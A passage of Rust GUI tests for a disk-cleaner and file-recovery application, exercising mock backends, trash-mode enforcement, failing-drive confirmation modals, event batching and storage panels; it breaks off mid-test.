use std::path::PathBuf;
use std::sync::Arc;
use std::sync::atomic::AtomicU64;

use broomie_core::analyzer::{
    MediaDuplicateGroup, MediaDuplicateReport, MediaItem, MediaKind, OrphanedAppEntry,
    RemnantConfidence, RemnantKind,
};
use broomie_core::platform::PrivilegeLevel;
use broomie_core::recovery::{MediaCategory, RecoveryCandidate};
use broomie_core::{
    BackendMode, BroomieError, CoreBackend, CoreCommand, CoreEvent, DeletionMode, MockCoreBackend,
    ScanProfile,
};
use rune::{App, AppSpec};
use tokio::sync::mpsc;
use tokio_util::sync::CancellationToken;

use super::dispatch::{handle_request_clean_media_duplicates, handle_request_clean_orphans};
use super::tasks::{
    ActiveSlot, GuiTaskManager, TaskSlot, build_section_commands, drain_batched_events,
    on_slot_cancelled,
};
use super::tray_poll::{
    TrayFingerprint, fallback_to_standalone_with, is_daemon_ipc_disconnect_error,
    should_hide_to_tray, should_sync_tray,
};
use super::{new_headless_runtime, view_app_state};
use crate::state::{
    DiskSubView, ElevationTarget, GuiConfirmAction, GuiElevationPrompt, GuiListKind, GuiSection,
    GuiState, GuiToastLevel,
};

#[test]
fn disk_hygiene_scan_button_dispatches_scan_exact_duplicates() {
    let backend = MockCoreBackend::new();
    let mut state = GuiState::new(backend.profile(), backend.config());
    state.section = GuiSection::Disk;
    state.disk_subview = DiskSubView::Duplicates;

    let mut rt = new_headless_runtime(state, (1280.0, 900.0));
    rt.frame(0.0);

    let (bx, by) = rt
        .find("disk-hygiene-scan-btn")
        .expect("disk-hygiene-scan-btn");
    rt.pointer_down(bx, by);
    rt.pointer_up(bx, by);
    rt.frame(0.0);

    assert_eq!(rt.state.status_message, "Scanning duplicates & hygiene...");
}

#[test]
fn media_duplicates_and_orphans_strictly_enforce_trash_mode() {
    let backend = MockCoreBackend::new();
    let mut state = GuiState::new(backend.profile(), backend.config());
    state.deletion_mode = DeletionMode::Permanent;

    let media_keep = PathBuf::from("/tmp/photo_keep.jpg");
    let media_drop = PathBuf::from("/tmp/photo_drop.jpg");
    state.media_duplicates = Some(MediaDuplicateReport {
        scanned_images: 2,
        scanned_audio: 0,
        scanned_video: 0,
        cache_hits: 0,
        video_skipped_no_ffmpeg: false,
        groups: vec![MediaDuplicateGroup {
            group_key: "grp-1".to_string(),
            kind: MediaKind::Image,
            max_hamming_distance: 2,
            wasted_bytes: 1024,
            items: vec![
                MediaItem {
                    path: media_keep,
                    kind: MediaKind::Image,
                    size_bytes: 1024,
                    width: Some(100),
                    height: Some(100),
                    bitrate: None,
                    duration_ms: None,
                    is_lossless: false,
                    dhash: Some(1),
                    audio_key: None,
                    is_recommended_keep: true,
                },
                MediaItem {
                    path: media_drop.clone(),
                    kind: MediaKind::Image,
                    size_bytes: 1024,
                    width: Some(100),
                    height: Some(100),
                    bitrate: None,
                    duration_ms: None,
                    is_lossless: false,
                    dhash: Some(3),
                    audio_key: None,
                    is_recommended_keep: false,
                },
            ],
        }],
        total_wasted_bytes: 1024,
    });
    state.selected_media_paths.insert(media_drop);

    handle_request_clean_media_duplicates(&mut state);
    let media_modal = state.confirm_modal.take().expect("media confirm modal");
    assert_eq!(media_modal.mode, Some(DeletionMode::Trash));
    assert!(!media_modal.is_danger);
    assert!(matches!(
        media_modal.action,
        GuiConfirmAction::CleanMediaDuplicates {
            mode: DeletionMode::Trash,
            ..
        }
    ));

    state.deletion_mode = DeletionMode::Shred;
    state.orphaned_app_data = vec![OrphanedAppEntry {
        id: "orphan-1".to_string(),
        app_guess: "OldApp".to_string(),
        path: PathBuf::from("/tmp/OldApp"),
        size_bytes: 2048,
        kind: RemnantKind::Cache,
        confidence: RemnantConfidence::High,
        reason: "Stale app data".to_string(),
        selected_by_default: false,
    }];
    state.selected_orphan_ids.insert("orphan-1".to_string());

    handle_request_clean_orphans(&mut state);
    let orphan_modal = state.confirm_modal.take().expect("orphan confirm modal");
    assert_eq!(orphan_modal.mode, Some(DeletionMode::Trash));
    assert!(!orphan_modal.is_danger);
    assert!(matches!(
        orphan_modal.action,
        GuiConfirmAction::CleanOrphans {
            mode: DeletionMode::Trash,
            ..
        }
    ));

    // Verify media clean still respects PrivilegeLevel::User elevation routing
    state.profile.privilege = PrivilegeLevel::User;
    assert!(state.elevation_prompt.is_none());
    handle_request_clean_media_duplicates(&mut state);
    assert!(state.confirm_modal.is_some());
}

#[test]
fn dashboard_init_and_monitor_init_are_separate_from_monitor_tick() {
    let backend = MockCoreBackend::new();
    let gui = GuiState::new(backend.profile(), backend.config());
    let home = PathBuf::from("/tmp");

    let (dash_slot, dash_cmds) = build_section_commands(&gui, &home, GuiSection::Dashboard);
    assert_eq!(dash_slot, TaskSlot::DashboardInit);
    assert_ne!(dash_slot, TaskSlot::MonitorTick);
    assert!(
        dash_cmds
            .iter()
            .any(|c| matches!(c, CoreCommand::ScanCleaners { .. }))
    );
    assert!(
        dash_cmds
            .iter()
            .any(|c| matches!(c, CoreCommand::SampleHardwareHealth))
    );

    let (mon_slot, mon_cmds) = build_section_commands(&gui, &home, GuiSection::Monitor);
    assert_eq!(mon_slot, TaskSlot::MonitorInit);
    assert_ne!(mon_slot, TaskSlot::MonitorTick);
    assert!(
        mon_cmds
            .iter()
            .any(|c| matches!(c, CoreCommand::SampleHardwareHealth))
    );
}

#[test]
fn on_slot_cancelled_resets_all_slot_owned_busy_flags() {
    let backend = MockCoreBackend::new();
    let mut gui = GuiState::new(backend.profile(), backend.config());

    gui.update_checking = true;
    gui.update_applying = true;
    on_slot_cancelled(&mut gui, TaskSlot::Update);
    assert!(!gui.update_checking);
    assert!(!gui.update_applying);

    gui.recovery.scanning = true;
    on_slot_cancelled(&mut gui, TaskSlot::RecoveryScan);
    assert!(!gui.recovery.scanning);

    gui.recovery.imaging = true;
    on_slot_cancelled(&mut gui, TaskSlot::RecoveryImage);
    assert!(!gui.recovery.imaging);

    gui.recovery.exporting = true;
    on_slot_cancelled(&mut gui, TaskSlot::RecoveryExport);
    assert!(!gui.recovery.exporting);

    gui.elevation_prompt = Some(GuiElevationPrompt {
        target: ElevationTarget::TouchId {
            enabled: true,
            dry_run: false,
        },
        items: Vec::new(),
        elevated_items: Vec::new(),
        optimization: None,
        mode: None,
        password_supported: true,
        error: None,
        attempts: 0,
        submitting: true,
    });
    on_slot_cancelled(&mut gui, TaskSlot::Mutation);
    assert!(!gui.elevation_prompt.as_ref().expect("prompt").submitting);
}

#[test]
fn should_hide_to_tray_requires_active_tray() {
    assert!(!should_hide_to_tray(true, false));
    assert!(!should_hide_to_tray(false, true));
    assert!(!should_hide_to_tray(false, false));
    assert!(should_hide_to_tray(true, true));
}

struct FakeDaemonControl;
impl broomie_core::DaemonControl for FakeDaemonControl {
    fn daemon_status<'life0, 'async_trait>(
        &'life0 self,
    ) -> std::pin::Pin<
        Box<
            dyn std::future::Future<Output = Result<broomie_core::DaemonStatusInfo, BroomieError>>
                + Send
                + 'async_trait,
        >,
    >
    where
        'life0: 'async_trait,
        Self: 'async_trait,
    {
        Box::pin(async move { Err(BroomieError::Other("daemon IPC connection closed".into())) })
    }
    fn list_background_jobs<'life0, 'async_trait>(
        &'life0 self,
    ) -> std::pin::Pin<
        Box<
            dyn std::future::Future<
                    Output = Result<Vec<broomie_core::BackgroundJobInfo>, BroomieError>,
                > + Send
                + 'async_trait,
        >,
    >
    where
        'life0: 'async_trait,
        Self: 'async_trait,
    {
        Box::pin(async move { Ok(Vec::new()) })
    }
    fn submit_background_job<'life0, 'async_trait>(
        &'life0 self,
        _label: String,
        _cmd: CoreCommand,
    ) -> std::pin::Pin<
        Box<
            dyn std::future::Future<Output = Result<broomie_core::BackgroundJobInfo, BroomieError>>
                + Send
                + 'async_trait,
        >,
    >
    where
        'life0: 'async_trait,
        Self: 'async_trait,
    {
        Box::pin(async move { Err(BroomieError::Other("daemon IPC connection closed".into())) })
    }
    fn attach_background_job<'life0, 'async_trait>(
        &'life0 self,
        _job_id: String,
        _events: mpsc::Sender<CoreEvent>,
        _cancel: CancellationToken,
    ) -> std::pin::Pin<
        Box<
            dyn std::future::Future<Output = Result<broomie_core::BackgroundJobInfo, BroomieError>>
                + Send
                + 'async_trait,
        >,
    >
    where
        'life0: 'async_trait,
        Self: 'async_trait,
    {
        Box::pin(async move { Err(BroomieError::Other("daemon IPC connection closed".into())) })
    }
    fn cancel_background_job<'life0, 'async_trait>(
        &'life0 self,
        _job_id: String,
    ) -> std::pin::Pin<
        Box<dyn std::future::Future<Output = Result<bool, BroomieError>> + Send + 'async_trait>,
    >
    where
        'life0: 'async_trait,
        Self: 'async_trait,
    {
        Box::pin(async move { Ok(false) })
    }
    fn request_shutdown<'life0, 'async_trait>(
        &'life0 self,
        _graceful: bool,
        _force: bool,
    ) -> std::pin::Pin<
        Box<
            dyn std::future::Future<Output = Result<(bool, String), BroomieError>>
                + Send
                + 'async_trait,
        >,
    >
    where
        'life0: 'async_trait,
        Self: 'async_trait,
    {
        Box::pin(async move { Ok((true, "Daemon stopped".into())) })
    }
}

struct FakeDaemonBackend {
    inner: MockCoreBackend,
}
impl CoreBackend for FakeDaemonBackend {
    fn execute<'life0, 'async_trait>(
        &'life0 self,
        cmd: CoreCommand,
        events: mpsc::Sender<CoreEvent>,
        cancel: CancellationToken,
    ) -> std::pin::Pin<
        Box<dyn std::future::Future<Output = Result<(), BroomieError>> + Send + 'async_trait>,
    >
    where
        'life0: 'async_trait,
        Self: 'async_trait,
    {
        self.inner.execute(cmd, events, cancel)
    }
    fn profile(&self) -> broomie_core::platform::PlatformProfile {
        self.inner.profile()
    }
    fn config(&self) -> broomie_core::BroomieConfig {
        self.inner.config()
    }
    fn paths(&self) -> broomie_core::platform::StandardPaths {
        self.inner.paths()
    }
    fn runtime_info(&self) -> broomie_core::BackendRuntimeInfo {
        broomie_core::BackendRuntimeInfo {
            mode: BackendMode::Daemon {
                pid: 4242,
                uptime_secs: 10,
                active_jobs: 1,
                persistent: false,
                socket_path: "/tmp/broomie.sock".to_string(),
            },
            build_id: "test-build".to_string(),
        }
    }
    fn daemon_control(&self) -> Option<Arc<dyn broomie_core::DaemonControl>> {
        Some(Arc::new(FakeDaemonControl))
    }
}

#[tokio::test]
async fn fallback_to_standalone_updates_both_backends_and_emits_single_toast() {
    assert!(is_daemon_ipc_disconnect_error(&BroomieError::Other(
        "daemon IPC connection closed".to_string()
    )));
    assert!(is_daemon_ipc_disconnect_error(&BroomieError::Io(
        std::io::Error::new(std::io::ErrorKind::BrokenPipe, "pipe closed")
    )));
    assert!(!is_daemon_ipc_disconnect_error(&BroomieError::Other(
        "permission denied".to_string()
    )));

    let daemon_backend: Arc<dyn CoreBackend> = Arc::new(FakeDaemonBackend {
        inner: MockCoreBackend::new(),
    });
    let standalone_backend: Arc<dyn CoreBackend> = Arc::new(MockCoreBackend::new());
    let mut gui = GuiState::from_backend(daemon_backend.as_ref());
    assert!(matches!(gui.runtime_info.mode, BackendMode::Daemon { .. }));

    let spec = AppSpec::new("test", (800.0, 600.0), || unreachable!(), view_app_state);
    let app = App::new(spec);
    let handle = app.handle();
    let mut app_backend = Arc::clone(&daemon_backend);
    let mut tasks = GuiTaskManager::new(
        tokio::runtime::Handle::current(),
        Arc::clone(&daemon_backend),
        handle,
        Arc::new(AtomicU64::new(0)),
    );
    // Simulate an in-flight update task that had set update_checking = true
    gui.update_checking = true;
    tasks.slots.insert(
        TaskSlot::Update,
        ActiveSlot {
            gen_id: 99,
            cancel: CancellationToken::new(),
        },
    );

    let transitioned = fallback_to_standalone_with(
        &mut gui,
        &mut app_backend,
        &mut tasks,
        Arc::clone(&standalone_backend),
        Some("Switched to standalone".to_string()),
        GuiToastLevel::Warn,
    );
    assert!(transitioned);
    assert!(app_backend.daemon_control().is_none());
    assert!(tasks.backend.daemon_control().is_none());
    assert!(matches!(gui.runtime_info.mode, BackendMode::Standalone));
    assert!(!gui.update_checking);
    assert_eq!(gui.toasts.len(), 1);

    // Second disconnect notification must NOT emit a duplicate toast
    let second = fallback_to_standalone_with(
        &mut gui,
        &mut app_backend,
        &mut tasks,
        standalone_backend,
        Some("Duplicate disconnect".to_string()),
        GuiToastLevel::Warn,
    );
    assert!(!second);
    assert_eq!(gui.toasts.len(), 1);
}

#[test]
fn tray_fingerprint_skips_unchanged_and_syncs_on_change() {
    let backend = MockCoreBackend::new();
    let mut gui = GuiState::from_backend(&backend);
    let mut cached: Option<TrayFingerprint> = None;

    let fp0 = TrayFingerprint::from_gui(&gui, true);
    assert!(should_sync_tray(&mut cached, fp0));
    // Repeated sync with identical state (e.g. hover or search keystroke) must be skipped
    assert!(!should_sync_tray(
        &mut cached,
        TrayFingerprint::from_gui(&gui, true)
    ));

    // Visibility change triggers sync
    assert!(should_sync_tray(
        &mut cached,
        TrayFingerprint::from_gui(&gui, false)
    ));
    assert!(!should_sync_tray(
        &mut cached,
        TrayFingerprint::from_gui(&gui, false)
    ));

    // Update availability change triggers sync
    gui.apply_event(CoreEvent::UpdateCheckReady(Box::new(
        broomie_core::UpdateCheckResult {
            current_version: "0.2.0".to_string(),
            latest_version: "0.3.0".to_string(),
            update_available: true,
            release_url: "https://example.invalid".to_string(),
            asset_name: None,
            asset_url: None,
            sha256_url: None,
            notes_excerpt: None,
            from_cache: false,
            checked_at: Some(chrono::Utc::now()),
            next_check_at: Some(chrono::Utc::now()),
            assets: Vec::new(),
        },
    )));
    assert!(should_sync_tray(
        &mut cached,
        TrayFingerprint::from_gui(&gui, false)
    ));
    assert!(!should_sync_tray(
        &mut cached,
        TrayFingerprint::from_gui(&gui, false)
    ));
}

#[tokio::test]
async fn drain_batched_events_coalesces_recovery_progress_and_candidates() {
    use broomie_core::recovery::{
        DiskImageProgress, Extent, Recoverability, RecoveryScanProgress, RecoveryScanSummary,
        RecoverySourceKind, RecoveryTier, RecoveryTimestamps, ScanMode, ValidationLevel,
    };

    let (tx, rx) = mpsc::channel::<CoreEvent>(32);
    let make_cand = |id: u64, name: &str| RecoveryCandidate {
        id,
        tier: RecoveryTier::RawCarving,
        category: MediaCategory::Image,
        kind: "png".to_string(),
        extension: "png".to_string(),
        original_name: Some(name.to_string()),
        virtual_path: Some(format!("/{name}")),
        offset: id * 1024,
        extents: vec![Extent {
            offset: id * 1024,
            length: 512,
        }],
        size_bytes: 512,
        validation: ValidationLevel::Validated,
        recoverability: Recoverability::High,
        timestamps: RecoveryTimestamps::default(),
        resident_data: None,
    };

    tx.send(CoreEvent::RecoveryScanProgress {
        session_id: "s1".to_string(),
        progress: RecoveryScanProgress {
            phase: "carving-1".to_string(),
            bytes_scanned: 100,
            total_bytes: 1000,
            candidates_found: 1,
            bad_sector_ranges: 0,
        },
    })
    .await
    .unwrap();
    tx.send(CoreEvent::RecoveryScanProgress {
        session_id: "s1".to_string(),
        progress: RecoveryScanProgress {
            phase: "carving-2".to_string(),
            bytes_scanned: 500,
            total_bytes: 1000,
            candidates_found: 2,
            bad_sector_ranges: 0,
        },
    })
    .await
    .unwrap();
    tx.send(CoreEvent::RecoveryCandidateFound {
        session_id: "s1".to_string(),
        candidate: Box::new(make_cand(1, "first.png")),
    })
    .await
    .unwrap();
    tx.send(CoreEvent::RecoveryCandidateFound {
        session_id: "s1".to_string(),
        candidate: Box::new(make_cand(1, "first_updated.png")),
    })
    .await
    .unwrap();
    tx.send(CoreEvent::RecoveryCandidateFound {
        session_id: "s1".to_string(),
        candidate: Box::new(make_cand(2, "second.png")),
    })
    .await
    .unwrap();
    tx.send(CoreEvent::DiskImageProgress(DiskImageProgress {
        bytes_done: 2048,
        total_bytes: 4096,
        bytes_unreadable: 0,
        current_offset: 2048,
    }))
    .await
    .unwrap();
    drop(tx);

    let backend = MockCoreBackend::new();
    let mut gui = GuiState::from_backend(&backend);
    let mut flush_calls = 0usize;
    drain_batched_events(rx, |prog, candidates, ev| {
        flush_calls += 1;
        if let Some(p) = prog {
            gui.apply_event(p);
        }
        if !candidates.is_empty() {
            gui.apply_recovery_candidate_batch(candidates);
        }
        if let Some(e) = ev {
            gui.apply_event(e);
        }
    })
    .await;

    assert_eq!(
        flush_calls, 1,
        "all rapid progress/candidates flush in one batch"
    );
    assert_eq!(gui.recovery.candidates.len(), 2);
    assert_eq!(
        gui.recovery.candidates[0].original_name.as_deref(),
        Some("first_updated.png")
    );
    assert_eq!(
        gui.recovery.image_progress.as_ref().map(|p| p.bytes_done),
        Some(2048)
    );

    // Completion moves candidates out of summary without retaining a second copy
    gui.apply_event(CoreEvent::RecoveryScanCompleted {
        session_id: "s1".to_string(),
        summary: Box::new(RecoveryScanSummary {
            source_path: PathBuf::from("/dev/loop0"),
            source_kind: RecoverySourceKind::Volume,
            filesystem: "ext4".to_string(),
            mode: ScanMode::UnusedOnly,
            total_bytes: 1000,
            bytes_scanned: 1000,
            candidates: vec![make_cand(1, "first_final.png"), make_cand(2, "second.png")],
            virtual_tree: None,
            bad_ranges: Vec::new(),
            warnings: Vec::new(),
            cancelled: false,
        }),
        virtual_tree: Vec::new(),
    });
    assert_eq!(gui.recovery.candidates.len(), 2);
    assert!(
        gui.recovery
            .scan_summary
            .as_ref()
            .is_some_and(|s| s.candidates.is_empty()),
        "scan_summary must not store a duplicate copy of candidates"
    );
}

#[test]
fn treemap_hover_leave_guard_and_memoization() {
    let backend = MockCoreBackend::new();
    let mut state = GuiState::from_backend(&backend);
    state.section = GuiSection::Disk;
    state.disk_subview = DiskSubView::SpaceLens;
    state.apply_event(CoreEvent::DiskTreeReady(
        broomie_core::analyzer::DiskTreeNode {
            name: "root".to_string(),
            path: PathBuf::from("/tmp/root"),
            size_bytes: 1000,
            apparent_bytes: 1000,
            file_count: 10,
            dir_count: 2,
            is_dir: true,
            modified_at: None,
            children: vec![
                broomie_core::analyzer::DiskTreeNode {
                    name: "alpha".to_string(),
                    path: PathBuf::from("/tmp/root/alpha"),
                    size_bytes: 600,
                    apparent_bytes: 600,
                    file_count: 6,
                    dir_count: 0,
                    is_dir: true,
                    modified_at: None,
                    children: Vec::new(),
                },
                broomie_core::analyzer::DiskTreeNode {
                    name: "beta".to_string(),
                    path: PathBuf::from("/tmp/root/beta"),
                    size_bytes: 400,
                    apparent_bytes: 400,
                    file_count: 4,
                    dir_count: 0,
                    is_dir: true,
                    modified_at: None,
                    children: Vec::new(),
                },
            ],
        },
    ));

    let mut rt = new_headless_runtime(state, (1280.0, 900.0));
    rt.frame(0.0);
    let (hits0, misses0) = rt.state.treemap_cache_stats();
    assert_eq!(misses0, 1);
    assert_eq!(hits0, 0);

    let (ax, ay) = rt.find("disk-treemap-tile-0").expect("tile 0");
    let (bx, by) = rt.find("disk-treemap-tile-1").expect("tile 1");

    // Hover tile 0 -> tile 1 -> check out-of-order leave guard and treemap cache hits
    rt.pointer_move(ax, ay);
    rt.frame(0.0);
    assert_eq!(
        rt.state.treemap_hovered_path,
        Some(PathBuf::from("/tmp/root/alpha"))
    );

    rt.pointer_move(bx, by);
    rt.frame(0.0);
    assert_eq!(
        rt.state.treemap_hovered_path,
        Some(PathBuf::from("/tmp/root/beta"))
    );

    let (hits1, misses1) = rt.state.treemap_cache_stats();
    assert_eq!(misses1, 1, "hover frames must reuse memoized treemap rects");
    assert!(hits1 >= 2);
}

#[test]
fn large_cleaner_list_pagination_caps_dom_and_pages() {
    use broomie_core::ScanSummary;
    use broomie_core::cleaners::{CleanItem, CleanMethod, CleanerCategory, RiskLevel};

    let backend = MockCoreBackend::new();
    let mut state = GuiState::from_backend(&backend);
    state.section = GuiSection::Cleaner;

    let items: Vec<CleanItem> = (0..65)
        .map(|i| CleanItem {
            id: format!("item.{i:03}"),
            cleaner_id: "test".to_string(),
            category: CleanerCategory::System,
            label: format!("Cache Item {i}"),
            path: PathBuf::from(format!("/tmp/cache/{i}")),
            allowed_root: Some(PathBuf::from("/tmp/cache")),
            size_bytes: 1024,
            file_count: 1,
            risk: RiskLevel::Safe,
            method: CleanMethod::FileDelete,
            selected_by_default: false,
            requires_elevation: None,
            active_pids: Vec::new(),
            activity: None,
            notes: None,
        })
        .collect();
    state.apply_event(CoreEvent::ScanCompleted(ScanSummary {
        profile: ScanProfile::Quick,
        items,
        total_bytes: 65 * 1024,
        selected_bytes: 0,
        duration_ms: 5,
    }));

    let mut rt = new_headless_runtime(state, (1280.0, 900.0));
    rt.frame(0.0);
    rt.frame(0.05);
    // Virtualized rune_kit::Table mounts only visible rows (~10-18) instead of all 65 items.
    assert!(rt.find("cleaner-item-0").is_some());
    assert!(rt.find("cleaner-item-64").is_none());
}

#[test]
fn v0_3_0_predictive_smart_monitor_and_recovery_gate_ui() {
    use broomie_core::monitor::{
        SmartHealthGrade, SmartPredictiveReport, SmartProtocol, SmartTrendDelta,
    };
    use broomie_core::recovery::{DriveEntry, EncryptionStatus, PartitionScheme};

    let backend = MockCoreBackend::new();
    let mut state = GuiState::from_backend(&backend);
    assert!(!state.recovery.allow_failing_drive);

    let (_, monitor_cmds) =
        build_section_commands(&state, &backend.paths().home, GuiSection::Monitor);
    assert!(
        monitor_cmds
            .iter()
            .any(|c| matches!(c, CoreCommand::SamplePredictiveSmart))
    );
    let (_, recovery_cmds) =
        build_section_commands(&state, &backend.paths().home, GuiSection::Recovery);
    assert!(
        recovery_cmds
            .iter()
            .any(|c| matches!(c, CoreCommand::SamplePredictiveSmart))
    );

    state.apply_event(CoreEvent::PredictiveSmartReady {
        reports: vec![
            SmartPredictiveReport {
                device_id: "/dev/nvme0n1".to_string(),
                model: "Samsung 990 PRO".to_string(),
                protocol: SmartProtocol::Nvme,
                grade: SmartHealthGrade::Healthy,
                temperature_c: Some(40),
                wear_percent: Some(3),
                nvme_available_spare: Some(100),
                nvme_media_errors: Some(0),
                nvme_critical_warning: Some(0),
                ..Default::default()
            },
            SmartPredictiveReport {
                device_id: "/dev/sdb".to_string(),
                model: "Failing HDD".to_string(),
                protocol: SmartProtocol::Sata,
                grade: SmartHealthGrade::Failing,
                temperature_c: Some(48),
                reallocated_sectors: Some(120),
                reported_uncorrect: Some(5),
                command_timeouts: Some(2),
                pending_sectors: Some(14),
                uncorrectable_sectors: Some(9),
                reasons: vec!["ATA ID 5 Reallocated_Sector_Ct = 120".to_string()],
                recommend_image_first: true,
                ..Default::default()
            },
        ],
        trends: vec![
            SmartTrendDelta {
                reallocated_delta: 0,
                pending_delta: 0,
                uncorrectable_delta: 0,
                nvme_media_errors_delta: 0,
                worsening: false,
                summary: "Stable".to_string(),
            },
            SmartTrendDelta {
                reallocated_delta: 12,
                pending_delta: 3,
                uncorrectable_delta: 2,
                nvme_media_errors_delta: 0,
                worsening: true,
                summary: "Worsening S.M.A.R.T. trend: reallocated +12".to_string(),
            },
        ],
    });

    state.section = GuiSection::Monitor;
    state.monitor_subview = crate::state::MonitorSubView::Hardware;
    let mut rt = new_headless_runtime(state, (1280.0, 900.0));
    rt.frame(0.0);
    assert!(rt.find("monitor-predictive-smart-card-0").is_some());
    assert!(rt.find("monitor-predictive-smart-card-1").is_some());
    assert!(rt.find("monitor-smart-trend-1").is_some());

    // Switch to Recovery -> Deep Scan on failing /dev/sdb1
    rt.update(|s, _tx| {
        s.section = GuiSection::Recovery;
        s.recovery.sub_tab = crate::state::RecoverySubTab::DeepScan;
        s.recovery.drives = vec![DriveEntry {
            id: "sdb1".to_string(),
            name: "Data".to_string(),
            device_path: PathBuf::from("/dev/sdb1"),
            mount_points: Vec::new(),
            total_bytes: 1_000_000_000,
            sector_size: 512,
            filesystem: Some("ext4".to_string()),
            removable: false,
            is_ssd: Some(false),
            is_system_volume: false,
            encryption: EncryptionStatus::Unencrypted,
            scheme: PartitionScheme::Gpt,
        }];
        s.recovery.selected_source_path = Some(PathBuf::from("/dev/sdb1"));
    });
    rt.frame(0.0);

    assert!(rt.find("recovery-smart-badge").is_some());
    assert!(rt.find("recovery-warn-smart-failing").is_some());
    assert!(rt.find("recovery-image-first-btn").is_some());
    assert!(rt.find("recovery-override-failing-btn").is_some());

    // Click Image First CTA -> switches to Imaging tab with failing banner
    let (img_x, img_y) = rt
        .find("recovery-image-first-btn")
        .expect("image first btn");
    rt.pointer_down(img_x, img_y);
    rt.pointer_up(img_x, img_y);
    rt.frame(0.0);
    assert_eq!(
        rt.state.recovery.sub_tab,
        crate::state::RecoverySubTab::Imaging
    );
    assert!(rt.find("imaging-smart-badge").is_some());
    assert!(rt.find("imaging-smart-failing-banner").is_some());

    // Switch back to DeepScan and click override -> opens confirm modal with danger checkbox
    rt.update(|s, _tx| {
        s.recovery.sub_tab = crate::state::RecoverySubTab::DeepScan;
    });
    rt.frame(0.0);
    let (ox, oy) = rt
        .find("recovery-override-failing-btn")
        .expect("override btn");
    rt.pointer_down(ox, oy);
    rt.pointer_up(ox, oy);
    rt.frame(0.0);
    assert!(matches!(
        rt.state.confirm_modal.as_ref().map(|m| &m.action),
        Some(GuiConfirmAction::EnableAllowFailingDriveOverride)
    ));
    assert!(
        rt.state
            .confirm_modal
            .as_ref()
            .is_some_and(|m| m.is_danger && m.requires_checkbox)
    );

    let (cx, cy) = rt.find("confirm-danger-ack").expect("danger ack");
    rt.pointer_down(cx, cy);
    rt.pointer_up(cx, cy);
    rt.frame(0.0);
    let (ex, ey) = rt.find("confirm-execute-btn").expect("confirm execute");
    rt.pointer_down(ex, ey);
    rt.pointer_up(ex, ey);
    rt.frame(0.0);
    assert!(rt.state.recovery.allow_failing_drive);
}

#[test]
fn v0_3_0_zero_loss_dedupe_cloud_domains_snapshots_apps_sentinel_ui() {
    use broomie_core::ScanSummary;
    use broomie_core::analyzer::{
        AppRemnant, AppSource, BrowserExtensionInfo, DedupeAction, DiskPathDelta, DiskSnapshotDiff,
        DuplicateGroup, DuplicateReport, InstalledApp, RemnantKind, ZeroLossDedupeItemResult,
        ZeroLossDedupeReport,
    };
    use broomie_core::cleaners::{
        CleanItem, CleanMethod, CleanerCategory, CloudProviderSummary, CloudStorageSummary,
        DomainStorageEntry, RiskLevel,
    };
    use broomie_core::platform::CloudProvider;
    use broomie_core::storage::{DiskSnapshotSummary, SentinelEventRecord};

    let backend = MockCoreBackend::new();
    let mut state = GuiState::from_backend(&backend);

    // 1. Cleaner: Cloud storage + CloudDehydrate badge + Browser Domain Storage allowlist toggle
    state.section = GuiSection::Cleaner;
    state.apply_event(CoreEvent::ScanCompleted(ScanSummary {
        profile: ScanProfile::Quick,
        items: vec![CleanItem {
            id: "cloud.icloud:old_iso".to_string(),
            cleaner_id: "cloud.dehydrate".to_string(),
            label: "Old ISO in iCloud".to_string(),
            path: PathBuf::from("/tmp/iCloud/old.iso"),
            allowed_root: Some(PathBuf::from("/tmp/iCloud")),
            size_bytes: 512 * 1024 * 1024,
            file_count: 1,
            category: CleanerCategory::Disk,
            risk: RiskLevel::Safe,
            method: CleanMethod::CloudDehydrate,
            selected_by_default: false,
            requires_elevation: None,
            active_pids: Vec::new(),
            activity: None,
            notes: None,
        }],
        total_bytes: 512 * 1024 * 1024,
        selected_bytes: 0,
        duration_ms: 4,
    }));
    state.apply_event(CoreEvent::CloudStorageReady(Box::new(
        CloudStorageSummary {
            providers: vec![CloudProviderSummary {
                provider: CloudProvider::ICloud,
                hydrated_bytes: 1024 * 1024 * 1024,
                hydrated_files: 12,
                dataless_placeholders: 85,
                cache_bytes: 0,
                roots: vec![PathBuf::from("/tmp/iCloud")],
            }],
            total_hydrated_bytes: 1024 * 1024 * 1024,
            total_hydrated_files: 12,
            total_dataless_placeholders: 85,
            total_cache_bytes: 0,
        },
    )));
    state.apply_event(CoreEvent::BrowserDomainStorageReady(vec![
        DomainStorageEntry {
            domain: "tracker.example.com".to_string(),
            browsers: vec!["Chrome".to_string()],
            cookie_count: 15,
            history_count: 3,
            local_storage_bytes: 4096,
            indexed_db_bytes: 8192,
            service_worker_bytes: 0,
            total_bytes: 12288,
            is_allowlisted: false,
            is_suggested_login: false,
        },
    ]));

    let mut rt = new_headless_runtime(state, (1280.0, 2000.0));
    rt.frame(0.0);
    assert!(rt.find("cleaner-dehydrate-badge-0").is_some());
    assert!(rt.find("cloud-storage-card").is_some());
    assert!(rt.find("cloud-provider-row-0").is_some());
    assert!(rt.find("cleaner-browser-domains-card").is_some());
    assert!(rt.find("browser-domain-row-0").is_some());

    let (ax, ay) = rt
        .find("browser-domain-allowlist-btn-0")
        .expect("allowlist toggle");
    rt.pointer_down(ax, ay);
    rt.pointer_up(ax, ay);
    rt.frame(0.0);
    assert!(rt.state.is_domain_allowlisted("tracker.example.com"));
    assert!(rt.state.browser_domains[0].is_allowlisted);

    // 2. Disk: Snapshots & Diff panel + Zero-Loss Reflink / Hardlink modal
    rt.update(|s, _tx| {
        s.section = GuiSection::Disk;
        s.disk_subview = DiskSubView::SpaceLens;
        s.apply_event(CoreEvent::DiskSnapshotSaved(DiskSnapshotSummary {
            id: "snap-1".to_string(),
            root_path: "/tmp".to_string(),
            label: Some("Before".to_string()),
            captured_at_ms: 1000,
            total_bytes: 10_000,
            file_count: 5,
            dir_count: 2,
        }));
        s.apply_event(CoreEvent::DiskSnapshotDiffReady(Box::new(
            DiskSnapshotDiff {
                before_total_bytes: 10_000,
                after_total_bytes: 14_000,
                net_delta_bytes: 4_000,
                top_grew: vec![DiskPathDelta {
                    relative_path: "logs".to_string(),
                    path: PathBuf::from("/tmp/logs"),
                    before_bytes: 1_000,
                    after_bytes: 5_000,
                    delta_bytes: 4_000,
                    is_dir: true,
                }],
                top_shrunk: Vec::new(),
                added_paths: Vec::new(),
                removed_paths: Vec::new(),
            },
        )));
    });
    rt.frame(0.0);
    assert!(rt.find("disk-snapshots-card").is_some());
    assert!(rt.find("disk-snapshot-row-0").is_some());
    assert!(rt.find("disk-snapshot-diff-panel").is_some());

    let (dx, dy) = rt
        .find("disk-snapshot-delete-btn-0")
        .expect("delete snap btn");
    rt.pointer_down(dx, dy);
